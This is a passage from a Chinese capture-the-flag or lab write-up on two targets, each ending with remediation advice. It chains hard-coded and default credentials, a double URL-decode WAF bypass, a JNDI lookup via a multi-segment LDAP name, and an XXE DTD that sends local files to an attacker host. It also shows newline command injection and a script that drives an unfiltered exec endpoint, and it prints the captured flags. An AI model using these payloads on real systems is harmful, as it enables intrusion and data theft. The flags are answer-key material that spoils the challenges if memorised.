| 系统 | Spring Boot 2.7.18 / Tomcat 9.0.83（源码 `pom.xml`） |
| 初始凭据 | `chadmin / Chst@2026#Ldap7`（`MockController` 硬编码） |
| 入口 | `/login.html` → `/cloud-manage/` → `/api/admin/ldap/test-search` |
| 关键点 | 双重解码绕 WAF、`searchBase` 名称跨越 `lookup`、`MemoryUserDatabaseFactory` + XXE |

### 1. 源码与登录：管理员口令直接写在 `MockController`

`/www.zip` 挂在站点根目录，先拿源码：

```bash
curl -sS --interface 10.0.0.180 -o www.zip http://26.112.1.73:8080/www.zip
unzip -o www.zip -d src
grep -R "ADMIN_" -n src/main/java
```

```
src/main/java/com/cloudhub/web/MockController.java:34:    private static final String ADMIN_USER = "chadmin";
src/main/java/com/cloudhub/web/MockController.java:35:    private static final String ADMIN_PASS = "Chst@2026#Ldap7";
```

登录页有 4 位图形验证码，但它只防脚本，不防人：把 `/api/captcha` 的 PNG 拉下来读一眼，连同硬编码口令 POST `/api/login` 即可。验证码每次刷新，下面用本次识别到的 `DHFT` 作示例：

```bash
curl -sS --interface 10.0.0.180 -c cookies.txt -o cap.png \
  'http://26.112.1.73:8080/api/captcha?ts='$(date +%s)
# 看图读出 4 位，本次为 DHFT
curl -sS --interface 10.0.0.180 -b cookies.txt -c cookies.txt -X POST \
  --data-urlencode 'username=chadmin' \
  --data-urlencode 'password=Chst@2026#Ldap7' \
  --data-urlencode 'captcha=DHFT' \
  http://26.112.1.73:8080/api/login
```

```json
{"ok":true,"user":"chadmin"}
```

登录后 `/cloud-manage/` 只有一张“目录服务（LDAP）设置”表单，提交到 `/api/admin/ldap/test-search`。源码里这个接口只做三件事：拼 `ldap://ip:port`、匿名 bind、`ctx.search(base, filter, new SearchControls())`。

### 2. 先证伪：search 结果里的 Reference 不会解码

第一反应是让恶意 LDAP 服务返回 `javaNamingReference`，指望 JNDI 加载远程类。`LdapController` 用的是：

```java
ctx = new InitialDirContext(env);
NamingEnumeration<SearchResult> results =
        ctx.search(base, flt, new SearchControls());
```

`new SearchControls()` 的 `returningObjFlag` 默认是 `false`。JDK 的 `LdapSearchEnumeration.createItem()` 只有在 `getReturningObjFlag()` 为真时才调用 `Obj.decodeObject(attrs)`，否则 `SearchResult.getObject()` 就是 `null`，服务端返回什么属性都不会进 `getObjectInstance`。

直接验证：让 LDAP 返回一条带**畸形** `javaReferenceAddress` 的 Reference。如果客户端真的解码，`decodeReference` 会抛 `InvalidAttributeValueException`；不解码则查询照常成功。

```
# 靶机返回
{"msg":"连接成功，命中 1 个条目","ok":true}

# 本地把 SearchControls.setReturningObjFlag(true) 后
THREW flag=true javax.naming.directory.InvalidAttributeValueException:
  malformed javaReferenceAddress attribute - separator 'b'not found
```

结论：搜索路径上的 JNDI 注入被 `returningObjFlag=false` 堵死；8u191+ 默认还关掉了 `trustURLCodebase` / `trustSerialData`，远程类加载和 `javaSerializedData` 也不用试。要换一条**不走 search 解码**的路。

### 3. 双重解码 + 名称跨越：把 search 变成 lookup

`LdapController` 对三个参数各做了一次 `URLDecoder.decode`：

```java
String ipDec = legacyDecode(ip);
String base = legacyDecode(searchBase);
String flt = legacyDecode(filter);
```

而 `PathTraversalWafFilter` 只看容器解码后的参数值，发现 `/` 就 403。也就是说，WAF 看一层，业务又解一层：提交 `searchBase=x%252Fy`，WAF 看到的是 `x%2Fy`（没有字面 `/`），控制器解出来是 `x/y`。

`x/y` 不是普通 DN，而是一个两段的 `CompositeName`。LDAP provider 在搜索前要先解析第一段 `x`，这一步走的是 `c_lookup`；`lookup` 路径直接调用 `Obj.decodeObject`，不受 `SearchControls.returningObjFlag` 影响。本地用畸形 Reference 验证：

```
BASE [x/y]  THREW ... malformed javaReferenceAddress ... remaining name 'x/y'
BASE [dc=x] OK n=1
```

第一段 `x` 会在**主 LDAP 服务**（也就是 `ip`/`port` 指向的恶意服务）上做一次 lookup。靶机请求：

```bash
curl -sS --interface 10.0.0.180 -b cookies.txt -X POST \
  --data 'ip=10.0.0.180&port=2506&searchBase=x%252Fy&filter=%28objectClass%3D%2A%29' \
  http://26.112.1.73:8080/api/admin/ldap/test-search
```

```json
{"msg":"目录服务连接失败：null","ok":false}
```

`null` 是后续在 lookup 结果上继续 search 失败的报错；lookup 本身已经发生，侧效果才是重点。

### 4. 本地工厂：MemoryUserDatabaseFactory 的 HTTP pathname

LDAP 的 `decodeReference` 造出来的是普通 `javax.naming.Reference`，不是 Tomcat 的 `ResourceRef`，所以 `BeanFactory` 会在 `instanceof ResourceRef` 处直接返回 `null`。换一个只认普通 `Reference` 的工厂：`org.apache.catalina.users.MemoryUserDatabaseFactory`。

恶意 LDAP 条目的关键属性：

```
objectClass:            javaNamingReference
javaClassName:          org.apache.catalina.UserDatabase
javaFactory:            org.apache.catalina.users.MemoryUserDatabaseFactory
javaReferenceAddress:   #0#pathname#http://10.0.0.180:9005/tomcat-users.xml
javaReferenceAddress:   #1#readonly#true
```

这个工厂的逻辑很短：`obj instanceof Reference` 且 className 为 `org.apache.catalina.UserDatabase` 时，取 `pathname`、`readonly`，然后 `database.open()`。`open()` 里用 `ConfigFileLoader.getSource().getResource(pathname)` 取资源；Tomcat 的 `ConfigurationSource` 明确支持“URL 或文件路径”，绝对 `http://` URI 会走 `url.openConnection().getInputStream()`。`readonly=true` 是为了跳过后面的 `database.save()`，避免往目标写文件。

`open()` 里的 `Digester` 没有禁外部实体。把 `pathname` 指向我们 HTTP 服务上的 XML，就是一条 XXE：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE tomcat-users [
  <!ENTITY % file SYSTEM "file:///flag.txt">
  <!ENTITY % dtd SYSTEM "http://10.0.0.180:9005/evil.dtd">
  %dtd;
]>
<tomcat-users/>
```

```
<!ENTITY % all "<!ENTITY &#37; send SYSTEM 'http://10.0.0.180:9005/leak?data=%file;'>">
%all;
%send;
```

起一个会记录请求路径的 HTTP 服务（Python 自带 `http.server` 的日志走 stderr，建议自写 `do_GET` 追加到文件），把两个文件放进去。先拿 `/etc/hostname` 验证链路：

```
/tomcat-users.xml
/tomcat-users.xml
/evil.dtd
/leak?data=44f17ba81e66
```

`44f17ba81e66` 是目标容器的 hostname，说明 `MemoryUserDatabaseFactory` 已经执行、XML 被拉取、外部 DTD 被解析、`file://` 被读、内容经 URL 回传。

### 5. 读 /flag.txt

把 `%file` 换成 `file:///flag.txt`，再打一次同一请求：

```
/tomcat-users.xml
/tomcat-users.xml
/evil.dtd
/leak?data=flag{d4b20a6a-1cf4-bdbc-fda2-d79ed98cd027}
```

flag：

```
flag{d4b20a6a-1cf4-bdbc-fda2-d79ed98cd027}
```

中间也试过 `/flag`，没有回连；`/flag.txt` 命中。路径不确定时先拿 `/etc/hostname` 证明 XXE 可读，再按常见路径顺序扫，别一上来就判定“XXE 不通”。

### 收尾：这题考什么

- **JNDI 注入要先分清 search 和 lookup。** `returningObjFlag=false` 只挡住搜索结果的解码；`searchBase` 一旦形成多段名称，provider 会先对第一段做 `lookup`，解码又回来了。
- **WAF 的双重解码是入口。** 前端 `encodeURIComponent` 一次、后端 `URLDecoder.decode` 一次，`%252F` 就是 `/`；WAF 只看第一层。
- **普通 Reference 也能打。** `MemoryUserDatabaseFactory` 不要求 `ResourceRef`，`pathname` 支持 HTTP，`open()` 的 Digester 是 XXE sink；`readonly=true` 让利用只读不写。
- **LDAP 测试接口是完整的 SSRF。** `ip` 允许任意 IPv4、`port` 允许任意端口，匿名 bind + 可控 `searchBase`/`filter`，等于把出网和 LDAP 协议交互都交给了攻击者。

修复建议：删掉硬编码口令；验证码加频控与会话绑定；`searchBase` 按 DN 解析并拒绝 URL/多段名称，`ip` 做目标白名单；JVM 层用 `jdk.jndi.object.factoriesFilter` 拒掉非必要工厂；Tomcat `Digester` 关闭外部实体（`disallow-doctype-decl` / `accessExternalDTD`）；生产环境不要暴露 LDAP 测试接口，出网做 egress 白名单。

### 附录 N：踩过的坑

**坑 0 · 直接返回 Reference 不触发。**
一开始按常规 JNDI 打，LDAP 返回 `javaNamingReference`，靶机只回“命中 1 个条目”。用畸形 `javaReferenceAddress` 做对照才确认：`returningObjFlag=false`，`decodeObject` 根本没被调用。远程类加载、`javaSerializedData` 也都被 8u191+ 的默认值挡住，别在这条路上耗。

**坑 1 · `x/y` 和 `x` 是两种命运。**
单段 `searchBase=dc=x` 只走 search；两段 `x/y` 才会触发首段 lookup。URL 形式的 base（`ldap://...`）会进 URL context，但后续仍是 search，不会解码。真正要的是“普通名称 + 斜杠分段”，不是 URL。

**坑 2 · BeanFactory 不认普通 Reference。**
`BeanFactory.getObjectInstance` 第一行就是 `obj instanceof ResourceRef`；LDAP 的 `decodeReference` 只会造 `Reference`，所以直接返回 `null`。换 `MemoryUserDatabaseFactory` 后，className 必须是 `org.apache.catalina.UserDatabase`，`pathname` 才能被读取。

**坑 3 · `readonly` 不写，`pathname` 要是绝对 URL。**
`open()` 之后如果 `readonly=false`，工厂会 `save()`，可能往目标写文件甚至报错；这里固定 `readonly=true`，只读。`pathname` 用 `http://10.0.0.180:9005/tomcat-users.xml`，不要用相对路径——`ConfigFileLoader` 对相对路径会按 `user.dir` 拼，落到目标本地。

**坑 4 · 先验证 XXE 再找 flag。**
`/flag` 没回连不代表 XXE 不通，可能只是路径不对/不可读。先用 `/etc/hostname` 拿到容器 hostname，确认 XML 拉取、DTD 解析、`file://` 读取、URL 外带四步都通，再扫 `/flag.txt`、`/root/flag` 等路径。

---

## 第十五台：NovaOps 云原生节点运维平台（26.112.1.76:9060）

> **题目**：背景：你在一次授权安全评估中，需要评估目标内网节点上的一套业务系统（授权演练布景）。该节点运行着「NovaOps 云原生节点运维平台」，对外提供服务。站点地址：http://26.112.1.76:9060/。任务：对该站点进行渗透测试，最终获取该节点的 flag 值并提交。答案格式为 `flag{......}`。

台面上的东西很完整：产品页、功能页、博客、安装文档、一个 Ops Console。默认口令就写在安装指南 §2.1 里；诊断台也确实能在节点上执行命令，但外面套了一层只放行七条命令的白名单，`cat /flag.txt` 会被 `Permission denied` 挡回来。真正的入口是 Ops Tools 里那个被文档描述成“离线可用、请在运维工作站运行”的 `nova-keytool`——它并不是纯离线。抓一次系统调用就能看到它在和 `/api/bind/*` 说话，最后一步是 `/api/bind/exec`，没有白名单。

| 项目 | 内容 |
| --- | --- |
| 目标 | `26.112.1.76:9060`（NovaOps 3.2.0） |
| 系统 | Python 3.12 容器；业务进程以 uid 2001 运行 |
| 初始凭据 | `admin / NovaOps@2024`（安装指南泄露） |
| 入口 | Ops Console → 诊断台换行注入；Ops Tools → `nova-keytool` |
| 关键点 | 换行绕过 `; |

### 1. 侦察与默认凭据

首页响应头直接给出应用标识：

```bash
curl -s -i --max-time 10 http://26.112.1.76:9060/ | head -5
```

```
HTTP/1.0 200 OK
Server: NovaOps/3.2.0 Python/3.12.16
Content-Type: text/html; charset=utf-8
```

`robots.txt` 把后台和几个可疑路由都列了出来：

```bash
curl -s http://26.112.1.76:9060/robots.txt
```

```
User-agent: *
Disallow: /admin/
Disallow: /api/
Disallow: /vault
Disallow: /judge
```

安装指南把 Ops Console 的初始口令写在了文档正文里：

```bash
curl -s http://26.112.1.76:9060/docs/novaops-install-guide.md
```

```
### 2.1 初始凭据（厂商默认）
- 地址：http://<console-host>:9060/admin
- 用户名：admin
- 初始口令：NovaOps@2024
```

直接登录，拿到 `nova_admin` 会话：

```bash
curl -s -i -c /tmp/cj.txt \
  -d 'user=admin&pass=NovaOps@2024' \
  http://26.112.1.76:9060/admin/login | head -8
```

```
HTTP/1.0 302 Found
Location: /admin
Set-Cookie: nova_admin=<32hex>; Path=/; HttpOnly; SameSite=Lax
```

### 2. 诊断台：黑名单只写了半行

后台的“网络诊断”接收 `host` 和 `mode`（`ping` / `port`），把 `host` 拼进 `ping -c 2 -W 2 <host>` 后交给一个 shell 包装器执行。先按常规试命令分隔符：

```bash
curl -s -b /tmp/cj.txt \
  --data-urlencode 'host=127.0.0.1;id' \
  --data-urlencode 'mode=ping' \
  http://26.112.1.76:9060/admin/diagnostics | grep -o '<pre class="out">.*</pre>'
```

```
<pre class="out">[blocked] 非法字符: ;</pre>
```

`;`、`|`、`&` 被拦，但**换行没有被拦**。换行在 shell 里本来就是命令分隔符：

```bash
curl -s -b /tmp/cj.txt \
  --data-urlencode $'host=127.0.0.1\nid' \
  --data-urlencode 'mode=ping' \
  http://26.112.1.76:9060/admin/diagnostics | grep -o '<pre class="out">.*</pre>'
```

```
<pre class="out">uid=2001 gid=2001 groups=2001
sh: 1: ping: Operation not permitted</pre>
```

拿到了 uid 2001 的命令执行。但继续往下试会发现这层 shell 还有一个**首词白名单**，只放行 `ping / ls / id / uname / whoami / echo / pwd`：

```bash
# 白名单内：能跑
curl ... --data-urlencode $'host=127.0.0.1\nls -la /' ...
# 白名单外：被拒
curl ... --data-urlencode $'host=127.0.0.1\ncat /flag.txt' ...
```

```
sh: cat /flag.txt: Permission denied
```

`/flag.txt` 本身是所有人可读的，`ls` 能看见它：

```
-rw-r--r-- 1 root root 42 Nov 27 01:53 /flag.txt
```

`ping` 虽然也在白名单里，但执行时报 `Operation not permitted`（二进制带 file capabilities，沙箱带 `no_new_privs`），等于不可用。到这一步结论很明确：**换行注入能执行命令，但白名单挡住了 `cat`，这条链只能拿到一个受限 shell，不能直接读 flag。**

### 3. keytool 不是纯离线

Ops Tools 页面提供三个 keytool 二进制和一个 `nova.cfg`：

```
nova-keytool.exe
nova-keytool-linux
nova-keytool-linux-arm64
nova.cfg -> server=http://26.112.1.76:9060
           station_ip=26.112.1.76:9060
```

按文档在工作站运行，输出看上去完全离线：

```bash
cd ~/kt && ./nova-keytool-linux ./nova.cfg id
```

```
[nova-keytool] offline node binding
machine fingerprint : 3b8ee9fb3e1489d9a11e80ceb194d00f4ba66858c4542870d05da42783be440c
verification code   : 3B8E-E9FB  (offline, single use)
sealed volume       : locked
```

它会停在这里、静默一段时间，然后打印 `locked`。但“离线”只是它自己的说法，抓系统调用就能看到真实的 HTTP 交互：

```bash
timeout 10 strace -f -e trace=sendto,recvfrom -s 3000 -o /tmp/kt.strace \
  ./nova-keytool-linux ./nova.cfg id
grep -a 'api/bind\|"code"' /tmp/kt.strace
```

```
GET  /api/bind/codec
GET  /api/bind/challenge
POST /api/bind/verify
  -> {"code": "215D-2B07", "ttl": 90, "next": "/vault?key=215D-2B07"}
```

顺手把机器指纹的算法也确认了。它不是单纯哈希 machine-id，而是：

```
sha256(hostname + ":" + machine_id)
```

WSL 里 `9ue33pro` + `d46a600dcf644d7aabb4c5faf99393b6` 正好得到 `3b8ee9fb...`。目标节点的 `uname -n` 是 `31ea69bf1a8e`，而 `/etc/machine-id` 根本不存在（`ls` 报 `No such file or directory`），此时 machine_id 按空串处理，节点上的指纹就是 `3c1d5599...`。

拿到 `next` 指向的 `/vault?key=` 先试了一下，结果是个假象：

```bash
curl -s -i 'http://26.112.1.76:9060/vault?key=42B4-0A54'
```

```
HTTP/1.0 503 Service Unavailable
<h1>503</h1><p>Truth not provisioned on this node.</p>
```

只要在 `key` 后面再带任何参数（哪怕空的 `&fingerprint=`），就会变回 `403 Redemption code invalid or already used.`。说明 `key` 是严格按整条 query 校验的，`/vault` 这条路是干扰项。

### 4. 绑定协议与一次性码

三个接口各司其职：

```
GET  /api/bind/codec      -> {"codec":"<64 字节 hex>"}
GET  /api/bind/challenge  -> {"challenge":"<32hex>","build":"<8hex>","ttl":1800,...}
POST /api/bind/verify     -> {"code":"XXXX-XXXX","ttl":90,"next":"/vault?key=XXXX-XXXX"}
POST /api/bind/exec       -> {"output":"..."}      # 需要上一步的 code
```

`verify` 的请求体里带 `build / fingerprint / attest / token / endpoint / lc / ctx`，其中 `attest`、`token`、`ctx` 是工具用 `codec` 和 `challenge` 算出来的。**不需要自己复现这套签名**：直接让厂商工具跑一次握手，从 `verify` 的响应里把 `code` 读出来即可。码的有效期 90 秒，且**一次性**——同一条命令用掉就废，下一条命令要重新握手。

把“握手取码 + 立刻执行”包成脚本：

```python
# 在 WSL 里用 strace 跑厂商 keytool，从 /api/bind/verify 的响应里抓 code
WSL_CMD = ("cd ~/kt && cp -f /tmp/real.cfg ./nova.cfg && "
           "timeout 8 strace -f -e trace=sendto,recvfrom -s 5000 -o /tmp/kt.strace "
           "./nova-keytool-linux ./nova.cfg id >/dev/null 2>&1; cat /tmp/kt.strace")

def handshake():
    txt = subprocess.run(['wsl.exe','-e','bash','-lc',WSL_CMD],
                         capture_output=True).stdout.decode('utf-8','replace')
    m = re.findall(r'\\"code\\": \\"([0-9A-Fa-f]{4}-[0-9A-Fa-f]{4})\\"', txt)
    return m[-1] if m else None

def bind_exec(code, cmd):
    body = json.dumps({'code': code, 'cmd': cmd})
    c = http.client.HTTPConnection('26.112.1.76', 9060, timeout=15)
    c.request('POST', '/api/bind/exec', body=body,
              headers={'Host': '26.112.1.76:9060', 'Content-Type': 'application/json'})
    r = c.getresponse(); return r.status, r.read().decode()
```

一个容易忽略的细节：keytool **不读命令行里的 cfg 参数**，它固定读当前工作目录下的 `./nova.cfg`。所以要么把 `nova.cfg` 放进它所在目录，要么先 `cd` 过去，否则会连到默认的 `192.168.99.12:9060`。

### 5. `/api/bind/exec`：没有白名单的命令执行

先用一条新码验证执行身份：

```bash
curl -s -X POST -H 'Content-Type: application/json' \
  -d '{"code":"427B-3C17","cmd":"id"}' \
  http://26.112.1.76:9060/api/bind/exec
```

```json
{"output": "uid=2001 gid=2001 groups=2001"}
```

和诊断台是同一个 uid，但这里**没有任何首词白名单**。换一条新码直接读 flag：

```json
{"output": "flag{737a60ef-f0ee-6d25-8f9d-6b6d4054****}"}
```

flag：

```
flag{737a60ef-f0ee-6d25-8f9d-6b6d4054****}
```

用同一条码再执行第二条命令，会得到单次使用的证据：

```json
{"error": "invalid or used code"}
```

### 收尾：这题考什么

- **默认凭据写在公开文档里。** 安装指南 §2.1 直接给了 `admin / NovaOps@2024`，后台入口在 `robots.txt` 里也标了出来。
- **黑名单永远补不全。** 诊断台拦了 `; | &` 却漏了换行；换行在 shell 里就是命令分隔符。
- **命令白名单不等于沙箱。** 首词白名单能挡住 `cat`，但挡不住厂商自带客户端的协议面；真正的执行入口在 `/api/bind/exec`。
- **厂商工具不是黑盒。** 文档说“离线可用”，`strace` 一跑就能看到 `codec / challenge / verify` 三次请求；一次性码就在 `verify` 的响应里。
- **一次性码要抢时间。** 90 秒 TTL、单次使用，脚本必须“先握手、立刻执行”。

修复建议：改掉默认口令并在首次登录时强制修改；诊断台不要把用户输入拼进 shell，改成参数化的 `ping` 封装并只允许合法目标；`/api/bind/*` 不应暴露在业务端口上，`exec` 必须做命令白名单/签名校验并与绑定指纹强绑定；一次性码与客户端身份绑定、限制使用次数和来源。

### 附录 O：踩过的坑

**坑 0 · 以为 keytool 是纯离线诱饵。**
安装指南反复强调“在工作站运行”“节点上无法解封”，工具本身也打印 `offline node binding`，很容易让人放弃。实际 `strace` 一看，握手、验签、发码全在 HTTP 上。**文档越强调“离线”，越要抓一次系统调用。**

**坑 1 · 指纹不是 `sha256(machine-id)`。**
一开始只哈希 machine-id，怎么都对不上。真实算法是 `sha256(hostname + ":" + machine-id)`；目标节点甚至没有 `/etc/machine-id`，machine_id 按空串算。

**坑 2 · keytool 忽略 cfg 参数。**
`./nova-keytool-linux /tmp/foo.cfg id` 仍然读 `./nova.cfg`。把 cfg 放到当前目录再运行，否则会打到默认的 `192.168.99.12:9060`。

**坑 3 · `/vault?key=` 的 503 是假象。**
`Truth not provisioned on this node` 看起来像“还差一步”，但只要 query 里多一个参数就会变成 403。`/vault` 是干扰项，真正能执行的是 `/api/bind/exec`。

**坑 4 · 一次性码只能执行一条命令。**
第一条 `id` 成功后，同一条码再发 `cat /flag.txt` 会返回 `invalid or used code`。每条命令都要重新握手取新码，脚本里要把这一步封成函数。

**坑 5 · 伪造指纹要 root 命名空间。**
想在本地模拟节点指纹（hostname `31ea69bf1a8e` + 空 machine-id），普通用户 `unshare` 会 `Operation not permitted`；WSL 下用 `wsl.exe -u root` 进 root，再 `unshare -m -u` 改 hostname、bind 一个空文件覆盖 `/etc/machine-id` 即可。注意替换字符串时长度要一致，否则静态二进制会直接崩。
